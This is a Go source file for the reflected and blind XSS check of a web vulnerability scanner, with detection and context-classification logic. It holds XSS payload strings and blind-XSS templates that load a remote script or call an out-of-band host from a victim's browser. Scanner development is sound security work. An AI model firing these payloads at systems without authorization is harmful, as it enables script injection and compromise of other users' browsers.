package checks

import (
        "bytes"
        "context"
        "crypto/rand"
        "encoding/hex"
        "fmt"
        "net/http"
        "net/url"
        "strings"

        "github.com/Zer0Daemon/tachyon/internal/engine"
        "github.com/Zer0Daemon/tachyon/internal/httpx"
        "github.com/Zer0Daemon/tachyon/internal/oob"
        "github.com/Zer0Daemon/tachyon/types"
)

type XSS struct{}

func NewXSS() *XSS { return &XSS{} }

func (x *XSS) ID() string          { return "X-001" }
func (x *XSS) Name() string        { return "XSS Scanner" }
func (x *XSS) Description() string { return "Fuzzes parameters and request bodies for reflected XSS" }

// xssPayloads builds an expanded set of reflection probes.
// The marker is embedded so we can confirm it appeared unescaped.
func xssPayloads(marker string) []string {
        return []string{
                // Script tag injection (various quote contexts)
                "<script>" + marker + "</script>",
                "'><script>" + marker + "</script>",
                "\"><script>" + marker + "</script>",

                // Event-handler injection (attribute context)
                "\"><svg/onload=" + marker + ">",
                "\"><img src=x onerror=" + marker + ">",
                "\"><details open ontoggle=" + marker + ">",
                "\"><body onload=" + marker + ">",

                // href / src context
                "javascript:" + marker,

                // Template / expression injection probes (SSTI signal)
                "{{" + marker + "}}",
                "${" + marker + "}",
        }
}

func (x *XSS) Run(ctx context.Context, client *httpx.Client, ep engine.Endpoint) ([]types.Finding, []engine.Endpoint, error) {
        marker := "tachyon" + randomHex(8)
        marker2 := "tachyon" + randomHex(8)

        base, err := url.Parse(ep.URL)
        if err != nil {
                return nil, nil, nil
        }

        params := ExtractParams(base)
        names := make([]string, 0, len(params))
        for _, p := range params {
                names = append(names, p.Name)
        }
        payloads := xssPayloads(marker)

        // Fire blind-XSS OOB probes. The payload only triggers when rendered
        // in a victim browser somewhere downstream (admin dashboard, support
        // ticket viewer, log-search UI). That's a blind finding by nature,
        // so the OOB callback is the only observable.
        x.fireOOB(ctx, client, base, names)

        // ----------------------------------------------------------------
        // Phase A: GET parameter fuzzing.
        // ----------------------------------------------------------------
        for _, p := range params {
                baseVal := BaselineValue(p)
                for _, payload := range payloads {
                        baseURL := *base
                        baseQ := baseURL.Query()
                        baseQ.Set(p.Name, baseVal)
                        baseQ.Set("_tachyon", randomHex(6))
                        baseURL.RawQuery = baseQ.Encode()
                        baseRsp, _ := client.Get(ctx, baseURL.String())

                        u := *base
                        q := u.Query()
                        q.Set(p.Name, payload)
                        q.Set("_tachyon", randomHex(6))
                        u.RawQuery = q.Encode()

                        rsp, err := client.Get(ctx, u.String())
                        if err != nil {
                                continue
                        }

                        if f := x.evaluateReflection(ctx, client, base, p.Name, payload, marker, marker2, baseVal, "GET", u.String(), baseURL.String(), baseRsp, rsp); f != nil {
                                return []types.Finding{*f}, nil, nil
                        }
                }
        }

        // ----------------------------------------------------------------
        // Phase B: POST body fuzzing — form-encoded and JSON.
        // ----------------------------------------------------------------
        for _, p := range params {
                for _, payload := range payloads {
                        for _, bodyType := range []string{"form", "json"} {
                                if f := x.tryPostPayload(ctx, client, base.String(), p.Name, payload, marker, bodyType); f != nil {
                                        return []types.Finding{*f}, nil, nil
                                }
                        }
                }
        }

        return nil, nil, nil
}

// xssOOBTemplates are blind-XSS payloads that ping an OOB endpoint when
// the injected value is rendered in a victim browser. Each %s becomes the
// minted callback URL. We rotate through script tags, img/onerror, and
// svg/onload so the payload survives across common sanitizers.
var xssOOBTemplates = []string{
        `<script src="%s"></script>`,
        `<img src=x onerror="fetch('%s')">`,
        `"><svg/onload="fetch('%s')">`,
        `"><script>new Image().src='%s'</script>`,
        `javascript:fetch('%s')`,
}

func (x *XSS) fireOOB(ctx context.Context, client *httpx.Client, base *url.URL, params []string) {
        provider := client.OOB()
        if provider == nil || !provider.Enabled() {
                return
        }
        for _, param := range params {
                for _, tmpl := range xssOOBTemplates {
                        if ctx.Err() != nil {
                                return
                        }
                        payload, ok := oob.MintFor(provider, oob.Context{
                                CheckID: "X-001",
                                URL:     base.String(),
                                Method:  http.MethodGet,
                                Param:   param,
                        })
                        if !ok {
                                return
                        }
                        injected := fmt.Sprintf(tmpl, payload.URL)
                        u := *base
                        q := u.Query()
                        q.Set(param, injected)
                        q.Set("_tachyon", randomHex(6))
                        u.RawQuery = q.Encode()
                        _, _ = client.Get(ctx, u.String())
                }
        }
}

// evaluateReflection checks whether the marker appears unescaped in an HTML
// response and, if so, performs a second-stage confirm with a different marker.
func (x *XSS) evaluateReflection(
        ctx context.Context, client *httpx.Client,
        base *url.URL, param, payload, marker, marker2, baseVal, method, reqURL, baseReqURL string,
        baseRsp, rsp *httpx.Response,
) *types.Finding {
        if rsp == nil {
                return nil
        }
        bodyStr := string(rsp.Body)
        ct := strings.ToLower(rsp.Header.Get("Content-Type"))
        isHTML := strings.Contains(ct, "text/html") || strings.Contains(ct, "application/xhtml")
        isJSON := strings.Contains(ct, "application/json") || strings.Contains(ct, "+json")

        if isHTML && strings.Contains(bodyStr, marker) && looksUnescaped(bodyStr, marker, payload) {
                ctxKind := classifyHTMLContext(bodyStr, marker)
                // Marker reflected inside an HTML comment is inert in
                // every major browser — skip it for the high-severity
                // XSS path. The JSON/info branch below still records
                // the reflection if the response type matches.
                if ctxKind == "comment" {
                        return nil
                }
                verified := false
                conf := 0.82
                m := "html-reflection+context"

                // Second-stage confirm: swap the marker.
                altPayload := strings.ReplaceAll(payload, marker, marker2)
                rsp2, rsp2URL := x.sendPayload(ctx, client, base, param, altPayload, method)
                if rsp2 != nil {
                        body2 := string(rsp2.Body)
                        ct2 := strings.ToLower(rsp2.Header.Get("Content-Type"))
                        if (strings.Contains(ct2, "text/html") || strings.Contains(ct2, "application/xhtml")) &&
                                looksUnescaped(body2, marker2, altPayload) &&
                                classifyHTMLContext(body2, marker2) == ctxKind {
                                verified = true
                                conf = 0.93
                                m = "double-reflection+context"
                        }
                }

                return &types.Finding{
                        VulnerabilityID: "X-001",
                        Severity:        "HIGH",
                        Description:     fmt.Sprintf("Reflected XSS %s at %s (Param: %s, Context: %s, Method: %s)", ternary(verified, "verified", "suspected"), reqURL, param, ctxKind, method),
                        Remediation:     "Implement output encoding and consider a strict Content-Security-Policy (CSP).",
                        Request:         types.ScanRequest{URL: reqURL, Method: method},
                        HTTPResponse:    rsp.Body,
                        Verification:    types.Verification{Status: ternary(verified, "verified", "suspected"), Confidence: conf, Method: m},
                        Evidence: []types.Evidence{
                                {
                                        Step:       "base",
                                        Title:      "Base Case: normal response",
                                        URL:        baseReqURL,
                                        StatusCode: func() int { if baseRsp == nil { return 0 }; return baseRsp.StatusCode }(),
                                        Snippet: func() string {
                                                if baseRsp == nil {
                                                        return ""
                                                }
                                                return snippetAround(string(baseRsp.Body), baseVal, 180)
                                        }(),
                                        Notes: "no attack payload",
                                },
                                {
                                        Step:       "trigger",
                                        Title:      "Trigger Case: payload response",
                                        URL:        reqURL,
                                        StatusCode: rsp.StatusCode,
                                        Snippet:    snippetAroundHighlighted(bodyStr, marker, 200),
                                        Notes:      "marker=" + marker + " payload=" + payload + " context=" + ctxKind,
                                },
                                {
                                        Step:  "confirm",
                                        Title: "Confirm: second marker reflected in same context",
                                        URL: func() string {
                                                if rsp2URL == "" {
                                                        return reqURL
                                                }
                                                return rsp2URL
                                        }(),
                                        StatusCode: func() int { if rsp2 == nil { return 0 }; return rsp2.StatusCode }(),
                                        Snippet: func() string {
                                                if rsp2 == nil {
                                                        return ""
                                                }
                                                return snippetAroundHighlighted(string(rsp2.Body), marker2, 200)
                                        }(),
                                        Notes: "confirm marker=" + marker2 + " payload=" + altPayload + " context=" + ctxKind,
                                },
                        },
                }
        }

        // JSON reflection: lower severity, still useful signal.
        if isJSON && strings.Contains(bodyStr, marker) {
                return &types.Finding{
                        VulnerabilityID: "X-010",
                        Severity:        "INFO",
                        Description:     fmt.Sprintf("Input reflection in JSON at %s (Param: %s)", reqURL, param),
                        Remediation:     "Ensure reflected input is never injected into HTML contexts without encoding.",
                        Request:         types.ScanRequest{URL: reqURL, Method: method},
                        HTTPResponse:    rsp.Body,
                        Verification:    types.Verification{Status: "verified", Confidence: 1.0, Method: "json-reflection+marker"},
                        Evidence: []types.Evidence{{
                                URL:        reqURL,
                                StatusCode: rsp.StatusCode,
                                Snippet:    snippetAround(bodyStr, marker, 200),
                                Notes:      "marker=" + marker,
                        }},
                }
        }

        return nil
}

// sendPayload issues a GET or POST request and returns the response + URL.
func (x *XSS) sendPayload(ctx context.Context, client *httpx.Client, base *url.URL, param, payload, method string) (*httpx.Response, string) {
        if method == http.MethodPost {
                // For POST confirm, send form-encoded with the altered payload.
                body := url.Values{param: {payload}}.Encode()
                req, err := http.NewRequest(http.MethodPost, base.String(), bytes.NewBufferString(body))
                if err != nil {
                        return nil, ""
                }
                req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
                rsp, err := client.Do(ctx, req)
                if err != nil {
                        return nil, ""
                }
                return rsp, base.String()
        }
        u := *base
        q := u.Query()
        q.Set(param, payload)
        q.Set("_tachyon", randomHex(6))
        u.RawQuery = q.Encode()
        rsp, err := client.Get(ctx, u.String())
        if err != nil {
                return nil, ""
        }
        return rsp, u.String()
}

// tryPostPayload sends a POST with the payload in form or JSON body and checks for reflection.
func (x *XSS) tryPostPayload(ctx context.Context, client *httpx.Client, targetURL, param, payload, marker, bodyType string) *types.Finding {
        var body string
        var ct string

        switch bodyType {
        case "json":
                body = fmt.Sprintf(`{"%s":%q}`, param, payload)
                ct = "application/json"
        default:
                body = url.Values{param: {payload}}.Encode()
                ct = "application/x-www-form-urlencoded"
        }

        req, err := http.NewRequest(http.MethodPost, targetURL, bytes.NewBufferString(body))
        if err != nil {
                return nil
        }
        req.Header.Set("Content-Type", ct)

        rsp, err := client.Do(ctx, req)
        if err != nil || rsp == nil {
                return nil
        }

        bodyStr := string(rsp.Body)
        respCT := strings.ToLower(rsp.Header.Get("Content-Type"))
        isHTML := strings.Contains(respCT, "text/html") || strings.Contains(respCT, "application/xhtml")

        if isHTML && strings.Contains(bodyStr, marker) && looksUnescaped(bodyStr, marker, payload) {
                ctxKind := classifyHTMLContext(bodyStr, marker)
                if ctxKind == "comment" {
                        return nil
                }
                return &types.Finding{
                        VulnerabilityID: "X-001",
                        Severity:        "HIGH",
                        Description:     fmt.Sprintf("Reflected XSS suspected at %s via POST %s body (Param: %s, Context: %s)", targetURL, bodyType, param, ctxKind),
                        Remediation:     "Implement output encoding and consider a strict Content-Security-Policy (CSP).",
                        Request:         types.ScanRequest{URL: targetURL, Method: http.MethodPost},
                        HTTPResponse:    rsp.Body,
                        Verification:    types.Verification{Status: "suspected", Confidence: 0.80, Method: "post-body+html-reflection+context"},
                        Evidence: []types.Evidence{{
                                URL:        targetURL,
                                StatusCode: rsp.StatusCode,
                                Snippet:    snippetAroundHighlighted(bodyStr, marker, 200),
                                Notes:      fmt.Sprintf("method=POST param=%s body_type=%s marker=%s context=%s", param, bodyType, marker, ctxKind),
                        }},
                }
        }

        return nil
}

// ---------------------------------------------------------------------------
// Utility helpers
// ---------------------------------------------------------------------------

func snippetAround(haystack, needle string, max int) string {
        if max <= 0 {
                max = 120
        }
        i := strings.Index(haystack, needle)
        if i < 0 {
                if len(haystack) > max {
                        return haystack[:max]
                }
                return haystack
        }
        start := i - max/2
        if start < 0 {
                start = 0
        }
        end := start + max
        if end > len(haystack) {
                end = len(haystack)
        }
        return haystack[start:end]
}

func snippetAroundHighlighted(haystack, needle string, max int) string {
        s := snippetAround(haystack, needle, max)
        if needle == "" {
                return s
        }
        return strings.Replace(s, needle, "[[["+needle+"]]]", 1)
}

func randomHex(nbytes int) string {
        if nbytes <= 0 {
                nbytes = 8
        }
        b := make([]byte, nbytes)
        _, _ = rand.Read(b)
        return hex.EncodeToString(b)
}

// looksUnescaped decides whether a reflected marker appears with its
// surrounding payload bytes intact — the prerequisite for the
// reflection to be exploitable as XSS. Implementation:
//
//  1. The exact payload must appear verbatim in the body. The marker
//     is a per-request 8-byte random, so the only way the full
//     payload string can land in the response is our injection path.
//     Any server-side encoding (HTML entity escaping, backslash
//     escaping inside JS strings, URL-encoding in attribute values)
//     breaks the exact match and we correctly classify the reflection
//     as escaped.
//
// The previous implementation always returned true, which meant every
// marker reflection on an HTML page was flagged as high-severity XSS —
// including cases where the server had dutifully escaped every
// dangerous byte. That was the dominant FP source for X-001.
func looksUnescaped(body, marker, payload string) bool {
        if !strings.Contains(body, marker) {
                return false
        }
        return strings.Contains(body, payload)
}

func ternary[T any](cond bool, a, b T) T {
        if cond {
                return a
        }
        return b
}

// classifyHTMLContext returns a coarse-grained label for where in the
// rendered HTML the marker landed. The label drives two downstream
// decisions: severity calibration (script/attribute contexts are more
// dangerous than plain text) and the FP gate in evaluateReflection
// (comment context is never exploitable so we drop the finding).
//
// Lookback is widened to 2KB because attribute values — particularly
// URL-like ones and JSON blobs inlined into data-* attributes — can
// legitimately push the opening quote well past the old 250-byte
// horizon, which caused quoted attribute contexts to be misreported
// as plain text.
func classifyHTMLContext(body, marker string) string {
        i := strings.Index(body, marker)
        if i < 0 {
                return "unknown"
        }
        start := i - 2048
        if start < 0 {
                start = 0
        }
        window := body[start:i]
        lower := strings.ToLower(window)

        // Comment context first — an unterminated <!-- anywhere before
        // the marker shadows every other classification, since the
        // browser parses everything until the next --> as comment
        // text. Reflection here is inert.
        if strings.LastIndex(lower, "<!--") > strings.LastIndex(lower, "-->") {
                return "comment"
        }

        // Script context: marker lives inside an open <script> block.
        if strings.LastIndex(lower, "<script") > strings.LastIndex(lower, "</script") {
                return "script"
        }

        // Attribute context: marker is inside a tag that hasn't closed.
        lastLT := strings.LastIndex(window, "<")
        lastGT := strings.LastIndex(window, ">")
        if lastLT > lastGT {
                tag := window[lastLT:]
                lowerTag := strings.ToLower(tag)
                if urlAttrReflection(lowerTag) {
                        return "url-attribute"
                }
                // Whichever quote character appears most recently
                // before the marker is the one the value is enclosed
                // in (or neither — unquoted attribute value).
                lastDQ := strings.LastIndex(tag, "\"")
                lastSQ := strings.LastIndex(tag, "'")
                switch {
                case lastDQ > lastSQ:
                        return "attribute-double-quote"
                case lastSQ > lastDQ:
                        return "attribute-single-quote"
                default:
                        return "attribute-unquoted"
                }
        }
        return "text"
}

// urlAttrReflection returns true when the marker is being rendered as
// the value of a URL-carrying attribute (href/src/action/formaction/
// xlink:href/ping/data). These contexts allow a `javascript:` scheme
// payload to execute in browsers that don't apply CSP to them, so
// they warrant their own label.
func urlAttrReflection(lowerTag string) bool {
        for _, attr := range []string{"href", "src", "action", "formaction", "xlink:href", "ping"} {
                needle := attr + "="
                idx := strings.LastIndex(lowerTag, needle)
                if idx < 0 {
                        continue
                }
                rest := lowerTag[idx+len(needle):]
                // The attribute value ends at the first unescaped space
                // or `>` — if either appears before the marker position,
                // this attribute isn't the one holding the marker.
                if strings.ContainsAny(rest, " \t\n\r>") {
                        continue
                }
                return true
        }
        return false
}
